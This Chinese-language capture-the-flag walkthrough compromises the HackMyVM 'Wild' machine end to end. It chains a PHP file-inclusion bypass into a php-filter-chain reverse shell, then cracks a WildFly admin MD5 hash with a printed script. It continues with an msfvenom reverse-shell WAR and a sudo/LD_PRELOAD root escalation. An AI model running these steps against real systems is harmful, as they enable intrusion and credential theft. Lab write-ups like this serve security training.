---
date: 2025-04-17T21:30:04+08:00
title : 'HackMyVM-Wild'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
~ » nmap -sVC -O 192.168.31.246 -p 22,80,8080,8443,9990 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-17 09:35 EDT
Nmap scan report for wild (192.168.31.246)
Host is up (0.0025s latency).

PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.2p1 Debian 2 (protocol 2.0)
| ssh-hostkey:
|   256 dd:83:da:cb:45:d3:a8:ea:c6:be:19:03:45:76:43:8c (ECDSA)
|_  256 e5:5f:7f:25:aa:c0:18:04:c4:46:98:b3:5d:a5:2b:48 (ED25519)
80/tcp   open  http     Apache httpd 2.4.57 ((Debian))
|_http-title: burger html5 landing page
|_http-server-header: Apache/2.4.57 (Debian)
8080/tcp open  http     WildFly Application Server 30.0.0 or later
|_http-open-proxy: Proxy might be redirecting requests
|_http-title: Welcome to WildFly
8443/tcp open  ssl/http WildFly Application Server 30.0.0 or later
|_http-title: Welcome to WildFly
| tls-alpn:
|_  http/1.1
| ssl-cert: Subject: commonName=localhost
| Not valid before: 2025-04-17T13:35:48
|_Not valid after:  2035-04-15T13:35:48
|_ssl-date: TLS randomness does not represent time
9990/tcp open  http     JBoss WildFly web console
| http-title: HAL Management Console
|_Requested resource was /console/index.html
MAC Address: 08:00:27:E0:EC:10 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.58 seconds

~ » gobuster dir -u http://192.168.31.246/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent  -x php,html,zip,txt
/.html                (Status: 403) [Size: 279]
/index.php            (Status: 200) [Size: 19390]
/.php                 (Status: 403) [Size: 279]
/images               (Status: 301) [Size: 317] [--> http://192.168.31.246/images/]
/about.php            (Status: 200) [Size: 3]
/css                  (Status: 301) [Size: 314] [--> http://192.168.31.246/css/]
/js                   (Status: 301) [Size: 313] [--> http://192.168.31.246/js/]
/fonts                (Status: 301) [Size: 316] [--> http://192.168.31.246/fonts/]
/recipe.php           (Status: 200) [Size: 2092]
/.php                 (Status: 403) [Size: 279]
/.html                (Status: 403) [Size: 279]
/server-status        (Status: 403) [Size: 279]

~ » gobuster dir -u http://192.168.31.246:8080/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent  -x php,html,zip,txt
/index.html           (Status: 200) [Size: 1590]
/console              (Status: 302) [Size: 0] [--> http://192.168.31.246:9990/console]
```

有些资源加载不了，禁用一下

一眼包含

这里需要加上 ./ 进行绕过，因为 ./ 可以绕过一些检测是不是在当前目录的一些检测（检测开头是不是 ./）

php://filter-chains 也成功

先去看一下 recipe.php 的源码

```text
<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Food</title>
    <link rel="stylesheet" href="https://maxcdn.bootstrapcdn.com/bootstrap/3.3.6/css/bootstrap.min.css" />
    <link rel="stylesheet" href="https://maxcdn.bootstrapcdn.com/font-awesome/4.6.3/css/font-awesome.min.css" />
    <link rel="stylesheet" href="css/flaticon.css" />
    <link rel="stylesheet" href="css/animate.css">
    <link rel="stylesheet" href="css/bootsnav.css">
    <link rel="stylesheet" href="css/color.css">
    <link rel="stylesheet" href="css/custom.css" />
</head>
<body data-spy="scroll" data-target="#navbar-menu" data-offset="100">
    <nav class="navbar navbar-default bootsnav no-background navbar-fixed black">
        <div class="container">
            <div class="navbar-header">
                <a class="navbar-brand" href="#"><img src="images/logo.png" class="logo" alt=""></a>
            </div>
        </div>
    </nav>
    <section id="block">
        <div class="container">
            <div class="row">
                <div class="col-md-8 col-md-offset-2">
                    <div class="feature">
                        <h1>Welcome !</h1>
<p style="color: red; font-weight: bold;font-size: 24px;">Choose a recipe :</p>
                        <ul class="list-group">
                            <li class="list-group-item"><a href="?file=fatty-burger.php">Fatty Burger</a></li>
                            <li class="list-group-item"><a href="?file=shack-burger.php">Shack Burger</a></li>
                            <li class="list-group-item"><a href="?file=cheddar-burger.php">Cheddar Junky Stuffed Burgers</a></li>
                        </ul>
                    </div>
                </div>
            </div>
        </div>
    </section>

    <script src="http://code.jquery.com/jquery-1.12.1.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/3.3.6/js/bootstrap.min.js"></script>
    <script src="js/bootsnav.js"></script>
</body>
</html>


<?php
ini_set('allow_url_include', '0');

function isForbidden($input) {
    return stripos($input, "iconv") !== false;
}

if(isset($_GET['file'])) {
    $file = $_GET['file'];

    if (isForbidden($file)) {
        echo "<div class='container'><div class='alert alert-danger'>Access denied !</div></div>";
    } elseif (strncmp($file, "/", 1) !== 0 && strncmp($file, "..", 2) !== 0) {
        @include($file);
    } else {
        echo "<div class='container'><div class='alert alert-danger'>Access denied !</div></div>";
    }
}
?>
```

这里需要绕过一下，使用我的 https://github.com/DingTom23/php-reverse-chains

直接

```text
php-reverse-chains (main o) » python3 re/php-filter-reverse-plus.py -e i -e2 % -r 192.168.31.187 1234 ' http://192.168.31.246/recipe.php?file='

(remote) www-data@wild.hmv:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

找一下 WildFly 的配置文件

```text
(remote) www-data@wild.hmv:/opt/wildfly/standalone/configuration$ ls -la
total 248
drwxr-xr-x 3 tod tod  4096 Apr 17 15:35 .
drwxr-xr-x 8 tod tod  4096 Nov  1  2023 ..
-rw------- 1 tod tod   711 Oct 18  2023 application-roles.properties
-rw------- 1 tod tod   935 Oct 18  2023 application-users.properties
-rw-r--r-- 1 tod tod  2072 Apr 17 15:35 application.keystore
-rw-rw-r-- 1 tod tod  1666 Apr 18 14:02 logging.properties
-rw------- 1 tod tod   661 Nov  1  2023 mgmt-groups.properties
-rw------- 1 tod tod  1119 Nov  1  2023 mgmt-users.properties
-rw-r--r-- 1 tod tod 38360 Oct 18  2023 standalone-full-ha.xml
-rw-r--r-- 1 tod tod 32890 Oct 18  2023 standalone-full.xml
-rw-r--r-- 1 tod tod 34489 Oct 18  2023 standalone-ha.xml
-rw-r--r-- 1 tod tod 12643 Oct 18  2023 standalone-load-balancer.xml
-rw-r--r-- 1 tod tod 26301 Oct 18  2023 standalone-microprofile-ha.xml
-rw-r--r-- 1 tod tod 23139 Oct 18  2023 standalone-microprofile.xml
-rw-r--r-- 1 tod tod 29543 Nov  4  2023 standalone.xml
drwxr-xr-x 4 tod tod  4096 Apr 18 14:02 standalone_xml_history
```

这里是不可读的，我们去 domain 中看一下

```text
(remote) www-data@wild.hmv:/opt/wildfly/domain/configuration$ ls -la
total 180
drwxr-xr-x 2 tod tod   4096 Nov  1  2023 .
drwxr-xr-x 4 tod tod   4096 Oct 18  2023 ..
-rw------- 1 tod tod    710 Oct 18  2023 application-roles.properties
-rw------- 1 tod tod    934 Oct 18  2023 application-users.properties
-rw-rw-r-- 1 tod tod   1023 Oct 18  2023 default-server-logging.properties
-rw-r--r-- 1 tod tod 125848 Oct 18  2023 domain.xml
-rw-r--r-- 1 tod tod   7277 Oct 18  2023 host-primary.xml
-rw-r--r-- 1 tod tod   7875 Oct 18  2023 host-secondary.xml
-rw-r--r-- 1 tod tod   7855 Oct 18  2023 host.xml
-rw-rw-r-- 1 tod tod   1525 Oct 18  2023 logging.properties
-rw------- 1 tod tod    661 Nov  1  2023 mgmt-groups.properties
-rw----r-- 1 tod tod   1113 Nov  1  2023 mgmt-users.properties

(remote) www-data@wild.hmv:/opt/wildfly/domain/configuration$ cat mgmt-users.properties
#
# Properties declaration of users for the realm 'ManagementRealm' which is the default realm
# for new installations. Further authentication mechanism can be configured
# as part of the <management /> in host.xml.
#
# Users can be added to this properties file at any time, updates after the server has started
# will be automatically detected.
#
# By default the properties realm expects the entries to be in the format: -
# username=HEX( MD5( username ':' realm ':' password))
#
# A utility script is provided which can be executed from the bin folder to add the users: -
# - Linux
#  bin/add-user.sh
#
# - Windows
#  bin\add-user.bat
#
#$REALM_NAME=ManagementRealm$ This line is used by the add-user utility to identify the realm name already used in this file.
#
# On start-up the server will also automatically add a user $local - this user is specifically
# for local tools running against this AS installation.
#
# The following illustrates how an admin user could be defined, this
# is for illustration only and does not correspond to a usable password.
#
administrator=3bfa7f34174555fe766d0e0295821742



(remote) www-data@wild.hmv:/opt/wildfly/domain/configuration$ grep -A 10 'security-realm' host.xml
            <security-realms>
                <identity-realm name="local" identity="$local"/>
                <properties-realm name="ManagementRealm">
                    <users-properties path="mgmt-users.properties" relative-to="jboss.domain.config.dir" digest-realm-name="ManagementRealm"/>
                    <groups-properties path="mgmt-groups.properties" relative-to="jboss.domain.config.dir"/>
                </properties-realm>
            </security-realms>
            <mappers>
                <simple-permission-mapper name="default-permission-mapper" mapping-mode="first">
                    <permission-mapping>
                        <principal name="anonymous"/>
                        <permission-set name="default-permissions"/>
                    </permission-mapping>
                    <permission-mapping match-all="true">
                        <permission-set name="login-permission"/>
                        <permission-set name="default-permissions"/>
                    </permission-mapping>

username_salt_md5.py
import hashlib
import threading
import queue
import argparse
import sys

# 配置参数
TARGET_HASH = "3bfa7f34174555fe766d0e0295821742"
USERNAME = "administrator"
REALM = "ManagementRealm"
```

THREADS = 8  # 默认线程数

```text
# 共享变量
found = False
lock = threading.Lock()

def calculate_hash(password):
```

"""计算WildFly格式的MD5哈希"""

```text
    s = f"{USERNAME}:{REALM}:{password}"
    return hashlib.md5(s.encode()).hexdigest()

def worker(pass_queue, result_queue):
```

"""工作线程函数"""

```text
    global found
    while not found and not pass_queue.empty():
        try:
            password = pass_queue.get_nowait()
            if calculate_hash(password) == TARGET_HASH:
                with lock:
                    if not found:
                        found = True
                        result_queue.put(password)
        except queue.Empty:
            return
        finally:
            pass_queue.task_done()

def load_passwords(filename):
```

"""加载字典文件到队列"""

```text
    pass_queue = queue.Queue()
    try:
        with open(filename, 'r', errors='ignore') as f:
            for line in f:
                pass_queue.put(line.strip())
```

print(f"[+] 已加载 {pass_queue.qsize()} 个密码")

```text
        return pass_queue
    except FileNotFoundError:
```

print(f"[-] 字典文件 {filename} 不存在")

```text
        sys.exit(1)

def main():
```

parser = argparse.ArgumentParser(description="WildFly密码哈希多线程破解工具")

parser.add_argument("wordlist", help="密码字典文件路径")

```text
    parser.add_argument("-t", "--threads", type=int, default=THREADS,
```

help=f"线程数 (默认: {THREADS})")

```text
    args = parser.parse_args()

    pass_queue = load_passwords(args.wordlist)
    result_queue = queue.Queue()

    # 创建并启动线程
    threads = []
    for _ in range(args.threads):
        t = threading.Thread(target=worker, args=(pass_queue, result_queue))
        t.daemon = True
        t.start()
        threads.append(t)

    # 显示进度
```

print(f"\n[+] 启动 {args.threads} 个线程开始破解...")

```text
    try:
        while not found and any(t.is_alive() for t in threads):
```

sys.stdout.write(f"\r待尝试密码: {pass_queue.qsize()} ")

```text
            sys.stdout.flush()
            threads[0].join(0.1)
    except KeyboardInterrupt:
```

print("\n[-] 用户中断操作")

```text
        sys.exit(0)

    if not result_queue.empty():
        password = result_queue.get()
```

print(f"\n\n[+] 密码破解成功: {password}")

```text
    else:
```

print("\n\n[-] 未在字典中找到匹配密码")

```text
if __name__ == "__main__":
    main()

~ » sudo python3 tools/misc/username_salt_md5.py -t 10000 /usr/share/wordlists/rockyou.txt
```

[+] 已加载 14344392 个密码

[+] 启动 10000 个线程开始破解...

待尝试密码: 7634933

[+] 密码破解成功: katarina9

使用凭证 administrator:katarina9

这里可以传 war 组件

```text
~ » msfvenom -p java/jsp_shell_reverse_tcp lhost 192.168.31.187 lport 4444 -f war -o shell.war
```

然后一直不成功，最后用的哥斯拉的 jsp_raw 编码进行上传，然后连接 http://192.168.31.246:8080/raw/raw.jsp

```text
(remote) tod@wild.hmv:/opt/wildfly/bin$ id
uid=1002(tod) gid=1002(tod) groups=1002(tod),100(users)

(remote) tod@wild.hmv:/opt/wildfly/bin$ sudo -l
Matching Defaults entries for tod on wild:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User tod may run the following commands on wild:
    (ALL : ALL) SETENV: NOPASSWD: /usr/bin/info
(remote) tod@wild.hmv:/opt/wildfly/bin$ sudo /usr/bin/info

(remote) tod@wild.hmv:/home/tod$ cat user.txt
c1cc7f5179a168ec93095695f20c9e3f


~ » cat vuln_helper/ld_preload.c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void __attribute__((constructor)) init() {
    setuid(0);
    setgid(0);
    system("chmod +s /bin/zsh");
}
~ » gcc vuln_helper/ld_preload.c --shared -fPIC -o ld.so

(remote) root@wild.hmv:/root$ cat root.txt
d8592e5a179d4b80e099f4c9a460c6e4
```
